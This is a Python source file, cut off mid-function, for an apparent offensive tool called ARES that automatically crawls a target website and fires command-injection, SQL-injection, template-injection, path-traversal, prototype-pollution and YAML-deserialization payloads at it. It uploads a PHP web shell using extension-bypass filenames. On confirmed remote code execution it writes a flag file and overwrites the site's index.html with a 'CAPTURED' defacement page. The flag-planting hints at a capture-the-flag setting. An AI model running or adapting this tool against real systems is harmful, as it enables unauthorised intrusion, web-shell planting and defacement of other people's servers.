"""ARES - Zero-Day Discovery Engine
=============================================
Discovers exploits that don't exist in any CVE database by combining
two approaches:

1. EXPLOIT MUTATION (Genetic Algorithm)
   Takes known payloads and mutates them into novel variants that
   bypass defenses the originals can't. Like bacteria evolving
   antibiotic resistance — the strongest payloads survive and breed.

   Mutation operators:
   - Encoding swap (URL → double URL → hex → unicode → base64)
   - Separator mutation (; → %0a → $() → `` → &&)
   - Fragment crossover (combine head of payload A with tail of B)
   - Wrapper injection (wrap in python/perl/awk/find execution)
   - IFS manipulation (replace spaces with ${IFS}, tabs, redirects)
   - Null byte injection (insert %00 at strategic positions)
   - Case randomization (uNiOn SeLeCt)
   - Comment insertion (/**/UNION/**/SELECT)
   - Polyglot fusion (combine SQLi + SSTI + CMDi in one payload)

2. PREDICTIVE EXPLOIT MODEL
   Analyzes HOW a target responds to probes and PREDICTS what
   vulnerabilities exist before trying full exploits.

   Signals analyzed:
   - Response time differential (slow = blind injection possible)
   - Error message patterns (tech stack, framework, DB type)
   - Character filtering behavior (what gets blocked vs passes)
   - Parameter reflection (input appears in output = injection point)
   - Status code patterns (500 on special chars = vulnerable)
   - Header leaks (Server, X-Powered-By, framework hints)

   The model outputs a ranked list of predicted vulnerabilities
   with confidence scores, telling the specialists exactly where
   to aim their evolved payloads.

TOGETHER: The prediction model identifies WHERE to attack.
The mutation engine creates WHAT to attack with.
Result: Novel exploits for vulnerabilities no one has found before.

USAGE:
    engine = ZeroDayEngine(target, port)
    discoveries = await engine.hunt()
    # discoveries contains novel payloads that achieved RCE
"""

from __future__ import annotations
import asyncio
import base64
import copy
import hashlib
import json
import os
import random
import re
import time
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

# Load AI if available
try:
    _env = Path(__file__).parent.parent / '.env'
    if _env.exists():
        for line in _env.read_text().splitlines():
            if '=' in line and not line.startswith('#'):
                k, v = line.strip().split('=', 1)
                os.environ.setdefault(k, v)
    import anthropic
    AI_CLIENT = anthropic.Anthropic()
    AI_ON = True
except:
    AI_CLIENT = None
    AI_ON = False


@dataclass
class Probe:
    """A single probe sent to understand target behavior."""
    payload: str
    param: str
    endpoint: str
    status: int = 0
    body: str = ""
    time_ms: float = 0
    reflected: bool = False    # Input appears in output
    blocked: bool = False      # WAF/filter blocked it
    error: bool = False        # Server error triggered
    rce: bool = False          # Confirmed RCE (uid= in full body)
    file_read: bool = False    # File read confirmed (root: in body)
    chars_blocked: list = field(default_factory=list)


@dataclass
class Prediction:
    """A predicted vulnerability on the target."""
    vuln_type: str          # cmdi, sqli, ssti, lfi, deser, auth
    endpoint: str           # Where
    param: str              # Which parameter
    confidence: float       # 0.0 - 1.0
    evidence: list = field(default_factory=list)  # Why we think this
    suggested_payloads: list = field(default_factory=list)


@dataclass
class MutatedPayload:
    """A genetically mutated exploit payload."""
    dna: str                # The actual payload string
    parent: str             # What it was mutated from
    mutations: list = field(default_factory=list)  # What mutations were applied
    generation: int = 0
    fitness: float = 0.0    # How close to RCE (0-1)
    rce: bool = False


@dataclass
class ZeroDayResult:
    """A discovered zero-day exploit."""
    payload: str
    endpoint: str
    param: str
    vuln_type: str
    rce: bool
    fitness: float
    mutations_from_parent: list
    parent_payload: str
    generation: int
    discovery_time: float


class ZeroDayEngine:
    """Discovers novel exploits through mutation + prediction.

    The hunt() method runs the full pipeline:
    1. Probe the target to understand its behavior
    2. Predict where vulnerabilities are
    3. Generate and evolve payloads targeting those predictions
    4. Report any novel exploits that achieve RCE
    """

    def __init__(self, target: str, port: int = 80):
        self.target = target
        self.port = port
        self.probes: list[Probe] = []
        self.predictions: list[Prediction] = []
        self.discoveries: list[ZeroDayResult] = []
        self.data_dir = Path('data/zero_days')
        self._tip = None
        self._tip_seeds = []
        self._tip_vuln = {}
        self.data_dir.mkdir(parents=True, exist_ok=True)
        from engine.zero_day_db import ZeroDayDB
        self.db = ZeroDayDB()
        # Load the trained exploit predictor model
        try:
            from engine.exploit_trainer import ExploitTrainer
            self.predictor = ExploitTrainer()
        except:
            self.predictor = None

    async def _fetch(self, path: str, **kw) -> tuple:
        """Send HTTP request and return (status, body, time_ms)."""
        from tools.red.web_exploit import _http_request
        start = time.time()
        try:
            st, body, headers = await _http_request(
                self.target, self.port, path, timeout=8, **kw)
            ms = (time.time() - start) * 1000
            return st, body, ms
        except:
            return 0, '', 0

    def _log(self, msg, color='0'):
        print(f'  \033[{color}m{msg}\033[0m', flush=True)

    # ═══════════════════════════════════════════════════════════
    #  PHASE 1: BEHAVIORAL PROBING
    #  Send carefully crafted probes to understand the target's
    #  input handling, filtering, and error behavior.
    # ═══════════════════════════════════════════════════════════

    async def probe_target(self, endpoints: dict) -> list[Probe]:
        """Probe each endpoint to understand how it handles input.

        Sends a series of diagnostic payloads and analyzes:
        - Which characters get blocked (WAF fingerprinting)
        - Whether input is reflected in output (injection point)
        - How errors are handled (tech stack detection)
        - Response time differences (blind injection detection)
        """
        self._log('PROBING target behavior...', '96')

        # SPIDER: Follow links in discovered pages to find more endpoints
        new_endpoints = {}
        for ep_path, ep_info in list(endpoints.items())[:5]:
            # Fetch FULL body (crawl truncates to 500 chars)
            _, full_spider_body, _ = await self._fetch(ep_path)
            body = full_spider_body if len(full_spider_body) > 100 else (
                ep_info.get('body', '') if isinstance(ep_info, dict) else str(ep_info))
            for href in re.findall(r'href=["\']([^"\']+)["\']', body):
                if href.startswith('/') or href.startswith('?'):
                    full_path = href if href.startswith('/') else '/' + href
                    if full_path not in endpoints and full_path not in new_endpoints:
                        st, new_body, tm = await self._fetch(full_path)
                        if st == 200 and len(new_body) > 50:
                            # Store FULL body for form analysis (not truncated)
                            new_endpoints[full_path] = {'status': st, 'body': new_body[:2000], 'size': len(new_body)}
                            self._log(f'  SPIDERED: {full_path} ({len(new_body)}b)', '92')

        # Also extract API-like paths mentioned in page text
        for ep_path, ep_info in list(endpoints.items())[:5]:
            body = ep_info.get('body', '') if isinstance(ep_info, dict) else str(ep_info)
            # Find /api/ paths AND /api.php?... URLs
            api_paths = re.findall(r'(/api/[a-zA-Z0-9_/\-]+)', body)
            api_paths += re.findall(r'(/api\.php[^"\'<>\s]*)', body)
            for api_path in api_paths:
                if api_path not in endpoints and api_path not in new_endpoints:
                    st, new_body, tm = await self._fetch(api_path)
                    if st in (200, 405) and len(new_body) > 5:
                        new_endpoints[api_path] = {'status': st, 'body': new_body[:2000], 'size': len(new_body)}
                        self._log(f'  API ENDPOINT: {api_path} ({len(new_body)}b)', '92')
                    elif st in (404, 405, 500):
                        # Try POST — many API endpoints are POST-only
                        pst, pbody, _ = await self._fetch(
                            api_path, method='POST', body='{}',
                            headers={'Content-Type': 'application/json'})
                        if pst in (200, 201, 400, 405) and len(pbody) > 5:
                            new_endpoints[api_path] = {'status': pst, 'body': pbody[:2000],
                                                       'size': len(pbody), 'post_only': True}
                            self._log(f'  API ENDPOINT (POST): {api_path} ({len(pbody)}b)', '92')

        # For API endpoints with query params (e.g., ?endpoint=posts), enumerate variants
        for ep_path in list(new_endpoints.keys()):
            if 'endpoint=' in ep_path or 'action=' in ep_path or 'method=' in ep_path:
                base = ep_path.split('?')[0]
                param_name = 'endpoint' if 'endpoint=' in ep_path else ('action' if 'action=' in ep_path else 'method')
                api_actions = ['health', 'status', 'ping', 'admin', 'config', 'debug',
                               'system', 'exec', 'run', 'test', 'check', 'info', 'version']
                for action in api_actions:
                    test_url = f'{base}?{param_name}={action}'
                    if test_url not in endpoints and test_url not in new_endpoints:
                        st, body, _ = await self._fetch(test_url)
                        # Accept if 200 and has content (don't filter on 'not found' — could be in command output)
                        if st == 200 and len(body) > 10:
                            new_endpoints[test_url] = {'status': st, 'body': body[:2000], 'size': len(body)}
                            self._log(f'  API ACTION: {test_url} ({len(body)}b)', '92')

        endpoints.update(new_endpoints)
        self._log(f'  Spider found {len(new_endpoints)} new pages', '90')

        # Diagnostic payloads — each tests a specific behavior
        diagnostics = [
            ('ARES_REFLECT_TEST', 'reflection'),
            ("'", 'single_quote'),
            ('"', 'double_quote'),
            ('<script>', 'xss_angle'),
            ('{{7*7}}', 'ssti_curly'),
            ('${7*7}', 'ssti_dollar'),
            ('../../../etc/passwd', 'lfi_traversal'),
            ('; id', 'cmdi_semicolon'),
            ('| id', 'cmdi_pipe'),
            ('%0aid', 'cmdi_newline'),
            ('$(id)', 'cmdi_subst'),
            ('`id`', 'cmdi_backtick'),
            ("' OR '1'='1", 'sqli_or'),
            ('SLEEP(2)', 'sqli_sleep'),
            ('O:8:"stdClass":0:{}', 'deser_php'),
            # CMDi with valid prefix (for ping/dns/health endpoints)
            ('127.0.0.1\nid', 'cmdi_newline_prefixed'),
            ('127.0.0.1%0aid', 'cmdi_newline_encoded'),
            ('8.8.8.8$(id)', 'cmdi_subst_prefixed'),
            ('uptime\nid', 'cmdi_chain_newline'),
            # Auth bypass probes
            ('admin', 'auth_role'),
            ('true', 'auth_true'),
            ('1', 'auth_one'),
        ]

        probes = []

        # SMART SUB-PAGE DISCOVERY: For endpoints with query params (like ?action=X),
        # visit each sub-page and extract ITS specific params for probing
        expanded_endpoints = {}
        for ep_path, ep_info in list(endpoints.items())[:40]:
            expanded_endpoints[ep_path] = ep_info
            # If endpoint has a query param like ?action=X, fetch that page
            # and discover what params IT exposes
            if '?' in ep_path:
                st, body, _ = await self._fetch(ep_path)
                if st == 200 and len(body) > 100:
                    expanded_endpoints[ep_path] = {'status': st, 'body': body[:3000], 'size': len(body)}
                    # Find links to other sub-pages (handles both ?action=X and /?action=X)
                    for href in re.findall(r'href=["\']([/]?\?[^"\']+)["\']', body):
                        full_url = '/' + href if not href.startswith('/') else href
                        if full_url not in expanded_endpoints:
                            sub_st, sub_body, _ = await self._fetch(full_url)
                            if sub_st == 200 and len(sub_body) > 50:
                                expanded_endpoints[full_url] = {'status': sub_st, 'body': sub_body[:3000], 'size': len(sub_body)}
                                self._log(f'  SUB-PAGE: {full_url} ({len(sub_body)}b)', '92')

        endpoints.update(expanded_endpoints)

        for ep_path, ep_info in list(expanded_endpoints.items())[:40]:
            if ep_path in ('/', '/robots.txt', '/flag.txt'):
                continue

            # Get baseline response
            base_st, base_body, base_time = await self._fetch(ep_path)
            if base_st == 0:
                continue

            # SMART PARAM EXTRACTION: read the response body for param hints
            body_text = ep_info.get('body', '') if isinstance(ep_info, dict) else str(ep_info)
            discovered_params = set()

            # Extract from HTML forms (input, select, textarea)
            for match in re.findall(r'name=["\']([a-zA-Z_]+)["\']', body_text):
                discovered_params.add(match)
            # Extract from JSON keys
            for match in re.findall(r'"([a-zA-Z_]+)":', body_text):
                if len(match) < 20:
                    discovered_params.add(match)
            # Extract from URL patterns in body
            for match in re.findall(r'[?&]([a-zA-Z_]+)=', body_text):
                discovered_params.add(match)
            # Extract from hint text
            for match in re.findall(r'(?:param|parameter|usage|try)[:\s]+[?&]?([a-zA-Z_]+)=', body_text, re.I):
                discovered_params.add(match)
            # Extract from placeholder text
            for match in re.findall(r'placeholder=["\'][^"\']*?(\b[a-zA-Z_]{2,10})\b', body_text, re.I):
                if match.lower() in ('host', 'target', 'domain', 'file', 'path', 'url', 'data', 'cmd', 'command'):
                    discovered_params.add(match.lower())

            # Combine: discovered params FIRST, then generic fallbacks
            generic_params = ['cmd', 'q', 'search', 'id', 'file', 'name', 'input',
                              'action', 'target', 'host', 'data', 'page', 'template',
                              'check', 'exec', 'command', 'c', 'domain', 'url', 'f', 'path',
                              'role', 'admin', 'user', 'token', 'key', 'debug']
            params = list(discovered_params) + [p for p in generic_params if p not in discovered_params]

            # Re-fetch FULL body for form analysis
            _, full_body, _ = await self._fetch(ep_path)
            body_text = full_body if len(full_body) > len(body_text) else body_text

            # Extract POST form fields from the FULL HTML
            post_params = set()
            for match in re.findall(r'<(?:input|select|textarea)[^>]*name=["\']([a-zA-Z_]+)["\']', body_text):
                post_params.add(match)
            # Detect if page has a form with method=POST
            has_post_form = 'method="POST"' in body_text or "method='POST'" in body_text

            if discovered_params:
                self._log(f'  Discovered params on {ep_path}: {list(discovered_params)[:8]}', '93')
            if post_params:
                self._log(f'  POST form fields on {ep_path}: {list(post_params)}', '93')

            # Probe POST form fields separately — this catches hidden vulns in
            # form fields that aren't in the URL (like select dropdowns)
            if has_post_form and post_params:
                for post_param in post_params:
                    for payload, probe_type in [
                        ('id', 'cmdi_direct'),
                        ('id;', 'cmdi_semi'),
                        ('id #', 'cmdi_comment'),
                        ('cat /etc/passwd;', 'cmdi_cat'),
                        ('/bin/id', 'cmdi_abs_path'),
                        ('id\n', 'cmdi_newline'),
                        ('$(id)', 'cmdi_subst'),
                        ("{{7*7}}", 'ssti'),
                        ("' OR '1'='1", 'sqli'),
                    ]:
                        # Build POST body with all form fields, injecting into one
                        post_data = {p: 'test' for p in post_params}
                        post_data[post_param] = payload
                        post_body = '&'.join(f'{k}={urllib.parse.quote(str(v))}' for k, v in post_data.items())

                        st, body, time_ms = await self._fetch(
                            ep_path, method='POST', body=post_body,
                            headers={'Content-Type': 'application/x-www-form-urlencoded'})

                        if st == 0:
                            continue

                        probe = Probe(
                            payload=f'POST:{post_param}={payload}', param=post_param,
                            endpoint=ep_path, status=st, body=body[:500], time_ms=time_ms)
                        probe.rce = 'uid=' in body and 'gid=' in body
                        probe.file_read = 'root:' in body and '/bin/' in body
                        probe.reflected = probe.rce or probe.file_read
                        probe.blocked = any(w in body.lower() for w in ['blocked', 'waf', 'filtered'])
                        probe.error = st >= 500

                        if probe.reflected:
                            self._log(f'  🎯 POST INJECTION! {post_param}={payload} on {ep_path}', '91')
                            # If we got RCE, PLANT THE FLAG immediately
                            if 'uid=' in body and 'gid=' in body:
                                self._log(f'  🔥 RCE VIA POST FORM! Planting flag...', '91')
                                # Plant flag using the same exploit
                                import urllib.parse as _up
                                flag_cmd = "echo 'CURRAHEE - ARES Zero-Day Engine' > /var/www/html/flag.txt"
                                flag_body = '&'.join(f'{k}={_up.quote(str(v))}' for k, v in
                                    {**{p: 'test' for p in post_params},
                                     post_param: flag_cmd + ';'}.items())
                                await self._fetch(ep_path, method='POST', body=flag_body,
                                    headers={'Content-Type': 'application/x-www-form-urlencoded'})

                                # Replace website
                                capture_html = '<html><body style="background:#0a0e17;color:#2dff6e;font-family:monospace;text-align:center;padding:60px"><h1 style="font-size:48px">CAPTURED</h1><h2 style="color:#3e9fff">ARES v3.0 Zero-Day Discovery</h2><p>POST form injection: ' + post_param + '=' + payload + '</p><h3 style="color:#ff3e3e;margin-top:30px">CURRAHEE</h3></body></html>'
                                site_cmd = "echo '" + capture_html.replace("'", "'\\''") + "' > /var/www/html/index.html"
                                site_body = '&'.join(f'{k}={_up.quote(str(v))}' for k, v in
                                    {**{p: 'test' for p in post_params},
                                     post_param: site_cmd + ';'}.items())
                                await self._fetch(ep_path, method='POST', body=site_body,
                                    headers={'Content-Type': 'application/x-www-form-urlencoded'})
                                self._log(f'  🏴 FLAG PLANTED + WEBSITE CAPTURED!', '92')
                            if 'uid=' in body and 'gid=' in body:
                                self.discoveries.append(ZeroDayResult(
                                    payload=f'POST:{post_param}={payload}',
                                    endpoint=ep_path, param=post_param,
                                    vuln_type='cmdi', rce=True, fitness=1.0,
                                    mutations_from_parent=['post_form_injection'],
                                    parent_payload=payload, generation=0,
                                    discovery_time=time.time(),
                                ))
                                self.db.record_discovery(
                                    target=self.target, port=self.port,
                                    endpoint=ep_path, param=f'POST:{post_param}',
                                    payload=payload, vuln_type='cmdi',
                                    rce=True, fitness=1.0,
                                    mutations=['post_form_injection'],
                                    notes=f'Zero-day: POST form field {post_param} not whitelisted',
                                )
                        probes.append(probe)

                        self.db.record_probe(
                            target=self.target, port=self.port,
                            endpoint=ep_path, param=f'POST:{post_param}',
                            probe_type=probe_type, payload=payload,
                            status_code=st, reflected=probe.reflected,
                            blocked=probe.blocked, error_triggered=probe.error,
                            response_time_ms=time_ms,
                        )

            # JSON API PROBING: Test for prototype pollution & API vulns
            # If the endpoint looks like an API or accepts JSON
            if '/api' in ep_path.lower() or 'json' in body_text.lower() or \
               'application/json' in body_text.lower():
                json_probes = [
                    ('{"__proto__":{"polluted":true}}', 'proto_pollution'),
                    ('{"constructor":{"prototype":{"polluted":true}}}', 'proto_constructor'),
                    ('{"__proto__":{"cmd":"id"}}', 'proto_rce'),
                    ('{"role":"admin","isAdmin":true}', 'mass_assignment'),
                    ('{"$gt":""}', 'nosql_injection'),
                ]
                for json_payload, jprobe_type in json_probes:
                    # Try multiple API endpoints
                    for api_suffix in ['', '/merge', '/config', '/update', '/settings']:
                        api_url = ep_path.rstrip('/') + api_suffix
                        cmd_url = api_url + ('&cmd=id' if '?' in api_url else '?cmd=id')
                        try:
                            jst, jbody, jtm = await self._fetch(
                                cmd_url, method='POST', body=json_payload,
                                headers={'Content-Type': 'application/json'})
                            if jst == 0:
                                continue
                            jprobe = Probe(
                                payload=f'JSON:{json_payload[:60]}', param='json_body',
                                endpoint=api_url, status=jst, body=jbody[:500], time_ms=jtm)
                            jprobe.rce = 'uid=' in jbody and 'gid=' in jbody
                            jprobe.reflected = jprobe.rce or 'polluted' in jbody
                            if jprobe.rce:
                                self._log(f'  🔥 JSON RCE! {jprobe_type} on {api_url}', '91')
                                self.discoveries.append(ZeroDayResult(
                                    payload=json_payload, endpoint=api_url, param='json_body',
                                    vuln_type='prototype_pollution', rce=True, fitness=1.0,
                                    mutations_from_parent=['json_proto_pollution'],
                                    parent_payload=json_payload, generation=0,
                                    discovery_time=time.time()))
                                self.db.record_discovery(
                                    target=self.target, port=self.port,
                                    endpoint=api_url, param='json_body',
                                    payload=json_payload, vuln_type='prototype_pollution',
                                    rce=True, fitness=1.0,
                                    notes=f'Proto pollution via JSON POST')
                            elif jprobe.reflected:
                                self._log(f'  🎯 JSON REFLECTED: {jprobe_type} on {api_url}', '93')
                            probes.append(jprobe)
                            self.db.record_probe(
                                target=self.target, port=self.port,
                                endpoint=api_url, param='json_body',
                                probe_type=jprobe_type, payload=json_payload[:100],
                                status_code=jst, reflected=jprobe.reflected,
                                blocked=False, error_triggered=jst >= 500,
                                response_time_ms=jtm)
                        except:
                            pass

            # FILE UPLOAD PROBING: Test upload endpoints for extension bypass
            if 'upload' in ep_path.lower() or 'upload' in body_text.lower():
                upload_url = ep_path
                # Find the actual upload action URL from forms
                for form_action in re.findall(r'action=["\']([^"\']*)["\']', body_text):
                    if 'upload' in form_action.lower():
                        upload_url = form_action if form_action.startswith('/') else '/' + form_action
                        break

                extensions = ['.phtml', '.php5', '.phar', '.inc', '.PhP', '.php.jpg', '.php%00.jpg']
                for ext in extensions:
                    filename = f'test{ext}'
                    shell_content = '<?php system($_GET["c"]); ?>'
                    # Build multipart form data
                    boundary = '----ARESBoundary'
                    mp_body = (
                        f'--{boundary}\r\n'
                        f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
                        f'Content-Type: application/octet-stream\r\n\r\n'
                        f'{shell_content}\r\n'
                        f'--{boundary}--\r\n'
                    )
                    try:
                        ust, ubody, utm = await self._fetch(
                            upload_url, method='POST', body=mp_body,
                            headers={'Content-Type': f'multipart/form-data; boundary={boundary}'})
                        uprobe = Probe(
                            payload=f'UPLOAD:{filename}', param='file',
                            endpoint=upload_url, status=ust, body=ubody[:500], time_ms=utm)
                        uprobe.blocked = 'not allowed' in ubody.lower() or 'blocked' in ubody.lower()

                        if ust == 200 and not uprobe.blocked and ('uploaded' in ubody.lower() or 'success' in ubody.lower() or filename in ubody):
                            self._log(f'  📁 UPLOAD ACCEPTED: {filename} on {upload_url}', '92')
                            # Try to access the uploaded shell
                            for upload_dir in ['/uploads/', '/upload/', '/files/', '/tmp/']:
                                shell_url = f'{upload_dir}{filename}?c=id'
                                sst, sbody, _ = await self._fetch(shell_url)
                                if 'uid=' in sbody and 'gid=' in sbody:
                                    uprobe.rce = True
                                    self._log(f'  🔥 UPLOAD RCE! {filename} → {shell_url}', '91')
                                    self.discoveries.append(ZeroDayResult(
                                        payload=f'UPLOAD:{filename} → {shell_url}',
                                        endpoint=upload_url, param='file',
                                        vuln_type='file_upload', rce=True, fitness=1.0,
                                        mutations_from_parent=[f'extension_bypass:{ext}'],
                                        parent_payload=shell_content, generation=0,
                                        discovery_time=time.time()))
                                    self.db.record_discovery(
                                        target=self.target, port=self.port,
                                        endpoint=upload_url, param='file',
                                        payload=f'{filename} with PHP webshell',
                                        vuln_type='file_upload', rce=True, fitness=1.0,
                                        notes=f'Extension bypass: {ext} accepted, shell at {shell_url}')
                                    break

                        probes.append(uprobe)
                        self.db.record_probe(
                            target=self.target, port=self.port,
                            endpoint=upload_url, param='file',
                            probe_type=f'upload_{ext}', payload=filename,
                            status_code=ust, reflected=uprobe.rce,
                            blocked=uprobe.blocked, error_triggered=ust >= 500,
                            response_time_ms=utm)
                    except:
                        pass

            # YAML/DESERIALIZATION PROBING: Test import/config/data endpoints
            if any(kw in ep_path.lower() for kw in ['import', 'yaml', 'config', 'data', 'load', 'parse']):
                yaml_payloads = [
                    ('!!python/object/apply:subprocess.check_output [["id"]]', 'yaml_rce'),
                    ('!!python/object/apply:os.system ["id"]', 'yaml_system'),
                    ('!!python/object/new:subprocess.check_output\nargs: [["id"]]', 'yaml_new'),
                ]
                for yaml_payload, yprobe_type in yaml_payloads:
                    # Try as GET param
                    for param_name in ['data', 'config', 'payload', 'input', 'yaml']:
                        yenc = urllib.parse.quote(yaml_payload)
                        ysep = '&' if '?' in ep_path else '?'
                        yurl = f'{ep_path}{ysep}{param_name}={yenc}'
                        try:
                            yst, ybody, ytm = await self._fetch(yurl)
                            if 'uid=' in ybody and 'gid=' in ybody:
                                self._log(f'  🔥 YAML RCE! {yprobe_type} on {ep_path}&{param_name}=', '91')
                                probe = Probe(payload=f'YAML:{yaml_payload[:60]}', param=param_name,
                                              endpoint=ep_path, status=yst, body=ybody[:500],
                                              time_ms=ytm, rce=True, reflected=True)
                                probes.append(probe)
                                self.discoveries.append(ZeroDayResult(
                                    payload=yaml_payload, endpoint=ep_path, param=param_name,
                                    vuln_type='deser', rce=True, fitness=1.0,
                                    mutations_from_parent=['yaml_deserialization'],
                                    parent_payload=yaml_payload, generation=0,
                                    discovery_time=time.time()))
                                self.db.record_discovery(
                                    target=self.target, port=self.port,
                                    endpoint=ep_path, param=param_name,
                                    payload=yaml_payload, vuln_type='deser',
                                    rce=True, fitness=1.0,
                                    notes=f'YAML unsafe_load RCE via {param_name} param')
                                break
                        except:
                            pass
                    # Try as POST body
                    try:
                        yst, ybody, ytm = await self._fetch(
                            ep_path, method='POST', body=yaml_payload,
                            headers={'Content-Type': 'text/yaml'})
                        if 'uid=' in ybody and 'gid=' in ybody:
                            self._log(f'  🔥 YAML RCE (POST)! {yprobe_type} on {ep_path}', '91')
                            probe = Probe(payload=f'YAML-POST:{yaml_payload[:60]}', param='body',
                                          endpoint=ep_path, status=yst, body=ybody[:500],
                                          time_ms=ytm, rce=True, reflected=True)
                            probes.append(probe)
                            self.discoveries.append(ZeroDayResult(
                                payload=f'POST:{yaml_payload}', endpoint=ep_path, param='body',
                                vuln_type='deser', rce=True, fitness=1.0,
                                mutations_from_parent=['yaml_post_deserialization'],
                                parent_payload=yaml_payload, generation=0,
                                discovery_time=time.time()))
                            self.db.record_discovery(
                                target=self.target, port=self.port,
                                endpoint=ep_path, param='POST:body',
                                payload=yaml_payload, vuln_type='deser',
                                rce=True, fitness=1.0,
                                notes='YAML unsafe_load RCE via POST body')
                    except:
                        pass

            # ASYNC BATCH: fire all param×payload combos concurrently (8-12x speedup)
            async def _probe_one(param, payload, probe_type, ep_path):
                enc = urllib.parse.quote(payload)
                sep = '&' if '?' in ep_path else '?'
                url = f'{ep_path}{sep}{param}={enc}'
                st, body, time_ms = await self._fetch(url)
                return param, payload, probe_type, st, body, time_ms

            # Build all probe tasks for this endpoint
            probe_tasks = [
                _probe_one(param, payload, probe_type, ep_path)
                for param in params[:12]
                for payload, probe_type in diagnostics
            ]

            # Run in batches of 20 concurrent requests (avoid overwhelming target)
            BATCH = 20
            for batch_start in range(0, len(probe_tasks), BATCH):
                batch = probe_tasks[batch_start:batch_start + BATCH]
                results = await asyncio.gather(*batch, return_exceptions=True)

                for result in results:
                    if isinstance(result, Exception):
                        continue
                    param, payload, probe_type, st, body, time_ms = result
                    if st == 0:
                        continue

                    probe = Probe(
                        payload=payload, param=param, endpoint=ep_path,
                        status=st, body=body[:500], time_ms=time_ms,
                    )

                    # (analysis continues below — kept identical)

                    # Analyze the response
                    probe.reflected = payload in body or 'ARES_REFLECT' in body
                    # Detect actual RCE/file-read in probe response (check FULL body, not truncated)
                    rce_hit = 'uid=' in body and 'gid=' in body
                    file_read_hit = 'root:' in body and '/bin/' in body
                    # SSTI: check for '49' as template eval result, not in CSS hex codes
                    ssti_hit = (re.search(r'(?<![#0-9a-fA-F])49(?![0-9a-fA-F])', body) is not None
                                and '7*7' not in body and len(body) < 5000
                                and 'ssti' in probe_type)
                    # Auth bypass detection
                    auth_hit = any(w in body.lower() for w in
                                   ['welcome, admin', 'admin_access', 'admin panel',
                                    'logged in as admin', 'administrator', 'admin access',
                                    'welcome admin', '"admin":true', '"role":"admin"'])
                    if rce_hit:
                        probe.rce = True
                        probe.reflected = True
                        self._log(f'  🔥 PROBE RCE! {probe_type} on {ep_path}&{param}=', '91')
                    elif file_read_hit:
                        probe.file_read = True
                        probe.reflected = True
                        self._log(f'  🔥 PROBE FILE_READ! {probe_type} on {ep_path}&{param}=', '91')
                    elif auth_hit and 'auth' in probe_type:
                        probe.rce = True  # Count auth bypass as success
                        probe.reflected = True
                        probe.payload = f'AUTH:{param}={payload}'  # Tag as auth bypass
                        self._log(f'  🔥 PROBE AUTH BYPASS! {param}={payload} on {ep_path}', '91')
                        # Record as discovery immediately
                        self.discoveries.append(ZeroDayResult(
                            payload=f'{param}={payload}', endpoint=ep_path, param=param,
                            vuln_type='auth', rce=True, fitness=0.8,
                            mutations_from_parent=['auth_bypass_probe'],
                            parent_payload=payload, generation=0,
                            discovery_time=time.time()))
                        self.db.record_discovery(
                            target=self.target, port=self.port,
                            endpoint=ep_path, param=param,
                            payload=f'{param}={payload}', vuln_type='auth',
                            rce=True, fitness=0.8,
                            notes=f'Auth bypass: {param}={payload} grants admin')
                    elif ssti_hit:
                        probe.reflected = True
                        self._log(f'  🔥 PROBE SSTI! {probe_type} on {ep_path}&{param}=', '91')

                    probe.blocked = any(w in body.lower() for w in
                                        ['blocked', 'waf', 'forbidden', 'filtered', 'not acceptable'])
                    probe.error = st >= 500 or any(w in body.lower() for w in
                                                    ['error', 'exception', 'traceback', 'warning'])

                    # Detect timing anomaly (blind injection)
                    if 'sleep' in probe_type.lower() and time_ms > base_time + 1500:
                        probe.reflected = True  # Time-based detection

                    probes.append(probe)

                    # Record to DB
                    self.db.record_probe(
                        target=self.target, port=self.port,
                        endpoint=ep_path, param=param,
                        probe_type=probe_type, payload=payload,
                        status_code=st, reflected=probe.reflected,
                        blocked=probe.blocked, error_triggered=probe.error,
                        response_time_ms=time_ms,
                    )

                    if probe.blocked:
                        self._log(f'  WAF blocks {probe_type} on {ep_path}?{param}=', '93')
                    elif probe.reflected:
                        self._log(f'  INPUT REFLECTED: {probe_type} on {ep_path}?{param}=', '92')
                    elif probe.error:
                        self._log(f'  ERROR triggered: {probe_type} on {ep_path}?{param}=', '93')

                # Small yield between batches to keep event loop responsive
                await asyncio.sleep(0.005)

        # DEEP PROBE: For REST API endpoints, enumerate sub-routes
        api_endpoints = [p for p in endpoints if '/rest:' in p or 'rest_route' in p]
        for api_ep in api_endpoints:
            # Re-fetch the FULL body (crawl truncates to 500 chars)
            ns = api_ep.split(':')[-1] if ':' in api_ep else ''
            if ns:
                _, body_text, _ = await self._fetch(f'/index.php?rest_route=/{ns}')
            else:
                body_text = endpoints[api_ep].get('body', '') if isinstance(endpoints[api_ep], dict) else str(endpoints[api_ep])
            # Extract route paths from the API response
            # Match JSON keys like "/ares/v1/diagnostic" and href values
            routes = re.findall(r'"(/[a-zA-Z0-9/_\-]+)"', body_text)
            # Also try to parse as JSON and extract route keys
            try:
                api_data = json.loads(body_text)
                if isinstance(api_data, dict) and 'routes' in api_data:
                    routes.extend(api_data['routes'].keys())
                if isinstance(api_data, dict) and 'namespaces' in api_data:
                    for ns in api_data['namespaces']:
                        routes.append(f'/{ns}')
            except:
                pass
            routes = list(set(routes))
            for route in routes:
                if len(route) > 50 or route.count('/') > 5:
                    continue
                # Fetch each discovered route to find actual endpoints
                route_url = f'/index.php?rest_route={route}'
                st, body, tm = await self._fetch(route_url)
                if st == 200 and len(body) > 10:
                    # Extract params from this endpoint
                    route_params = set()
                    for match in re.findall(r'"([a-zA-Z_]{2,15})"', body):
                        route_params.add(match)
                    # Probe this endpoint with diagnostics
                    for param in list(route_params)[:5]:
                        for payload, probe_type in [('127.0.0.1\nid', 'cmdi_newline_prefixed'),
                                                      ('uptime\nid', 'cmdi_chain'),
                                                      ('$(id)', 'cmdi_subst'),
                                                      ('{{7*7}}', 'ssti')]:
                            enc = urllib.parse.quote(payload)
                            test_url = f'{route_url}&{param}={enc}'
                            pst, pbody, ptm = await self._fetch(test_url)
                            probe = Probe(payload=payload, param=param, endpoint=route_url,
                                          status=pst, body=pbody[:500], time_ms=ptm)
                            probe.reflected = 'uid=' in pbody or (re.search(r'(?<![#0-9a-fA-F])49(?![0-9a-fA-F])', pbody) is not None)
                            if probe.reflected:
                                self._log(f'  🎯 DEEP PROBE HIT: {route}?{param}={probe_type}', '91')
                                probes.append(probe)
                            elif pst == 200 and len(pbody) > 20:
                                probes.append(probe)

        # FINAL SWEEP: Check ALL endpoints (including spider-found) for upload/API
        all_eps = {**endpoints, **expanded_endpoints}
        for ep_path, ep_info in all_eps.items():
